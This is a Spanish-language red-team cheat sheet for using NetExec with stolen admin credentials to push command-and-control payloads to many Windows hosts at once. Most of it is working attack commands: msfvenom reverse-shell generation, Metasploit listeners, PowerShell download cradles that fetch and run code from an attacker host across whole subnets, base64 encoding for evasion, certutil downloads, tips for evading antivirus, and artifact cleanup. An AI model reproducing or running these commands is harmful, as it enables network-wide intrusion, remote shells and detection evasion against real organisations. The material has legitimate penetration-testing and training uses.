---
tags:
  - windows
  - active-directory
  - netexec
  - c2
  - reverse-shell
  - post-explotacion
  - ejecucion-remota
---
## Uso

NetExec es un excelente vector para distribuir payloads de C2 (Command and Control) a múltiples hosts de forma simultánea una vez se tienen credenciales válidas con privilegios. Se puede usar para lanzar agentes de frameworks como Metasploit, Sliver, Havoc, Covenant o cualquier otro, aprovechando la capacidad de ejecución remota de NetExec.

Casos de uso principales:
- Distribuir payloads de C2 a hosts donde se tiene admin
- Obtener sesiones persistentes en múltiples máquinas
- Combinar NetExec + Metasploit para comprometer rápidamente toda la red
- Upgrade de acceso de cmd a sesión Meterpreter/Beacon

---

## Cheat Sheet

```bash
# --- Metasploit + NetExec ---

# 1. Generar payload con msfvenom
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=<ATTACKER_IP> LPORT=443 -f exe -o shell.exe
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<ATTACKER_IP> LPORT=4444 -f ps1 -o shell.ps1

# 2. Configurar listener en Metasploit
msfconsole
use multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_https
set LHOST <ATTACKER_IP>
set LPORT 443
set ExitOnSession false
run -j

# 3. Servir el payload via HTTP
python3 -m http.server 80

# 4. Distribuir con NetExec (download cradle)
nxc smb <IP> -u <u> -p <p> -X "IEX(New-Object Net.WebClient).DownloadString('http://<ATTACKER_IP>/shell.ps1')"

# 5. O subir y ejecutar binario
nxc smb <IP> -u <u> -p <p> --put-file /tmp/shell.exe C:\\Windows\\Temp\\shell.exe
nxc smb <IP> -u <u> -p <p> -x 'C:\\Windows\\Temp\\shell.exe'

# --- Distribuir a múltiples hosts ---
nxc smb <IP>/24 -u <u> -p <p> -X "IEX(New-Object Net.WebClient).DownloadString('http://<ATTACKER_IP>/shell.ps1')"
nxc smb hosts_pwned.txt -u <u> -p <p> -X "<PAYLOAD>"

# --- Sliver / Havoc / otros C2 ---
# La técnica es igual: generar el implant/beacon del C2, servir via HTTP, y entregar con NetExec
# Ejemplo con Sliver:
# sliver> generate --http <ATTACKER_IP> --os windows --arch amd64 --save /tmp/implant.exe
nxc smb <IP> -u <u> -p <p> --put-file /tmp/implant.exe C:\\Windows\\Temp\\implant.exe
nxc smb <IP> -u <u> -p <p> -x 'C:\\Windows\\Temp\\implant.exe'

# --- WinRM como alternativa ---
nxc winrm <IP> -u <u> -p <p> -X "IEX(IWR 'http://<ATTACKER_IP>/shell.ps1' -UseBasicParsing)"

# --- Payload en base64 para evasión ---
$cmd = "IEX(New-Object Net.WebClient).DownloadString('http://<IP>/shell.ps1')"
$bytes = [System.Text.Encoding]::Unicode.GetBytes($cmd)
$b64 = [Convert]::ToBase64String($bytes)
nxc smb <IP> -u <u> -p <p> -x "powershell -enc $b64"

# --- Limpiar artefactos post-explotación ---
nxc smb <IP> -u <u> -p <p> -x 'del C:\\Windows\\Temp\\shell.exe'
```

Flujo recomendado:
```
1. Obtener credenciales con admin (spray / hash dump / etc.)
2. Verificar hosts con Pwn3d!: nxc smb <red>/24 -u <u> -p <p> | grep Pwn3d
3. Preparar payload del C2 y listener
4. Distribuir a todos los hosts comprometidos
5. Gestionar sesiones desde el C2
```

---

## Troubleshooting

**El payload se ejecuta pero no llega la sesión**
- Verificar conectividad de vuelta al atacante: `curl http://<ATTACKER_IP>` desde el target
- Firewall puede bloquear el puerto del C2; usar 80/443 (HTTP/HTTPS) para mayor evasión
- Comprobar que el listener está corriendo antes de ejecutar el payload

**AV/Defender bloquea el payload**
- Usar payload stageless cifrado
- Ofuscar con `Invoke-Obfuscation` o herramientas similares
- Considerar payloads en memoria sin tocar disco: `IEX` directamente
- Usar protocolos menos monitorizados: `WinRM`, `MSSQL`

**Download cradle falla (WebClient bloqueado)**
- Usar alternativas de PowerShell:
  ```powershell
  (IWR 'http://<IP>/shell.ps1' -UseBasicParsing).Content | IEX
  ```
- O usar certutil para descargar: `certutil -urlcache -split -f http://<IP>/shell.exe shell.exe`

**NetExec ejecuta pero no hay output**
- Con payloads de C2, el proceso padre (NetExec) puede terminar antes de que el agente conecte
- Esto es normal; el agente debe conectar de vuelta independientemente

**Múltiples sesiones del mismo host**
- Cada ejecución de NetExec puede generar una nueva sesión; gestionar en el C2
- Usar `--no-output` en NetExec para evitar que espere respuesta si no es necesaria
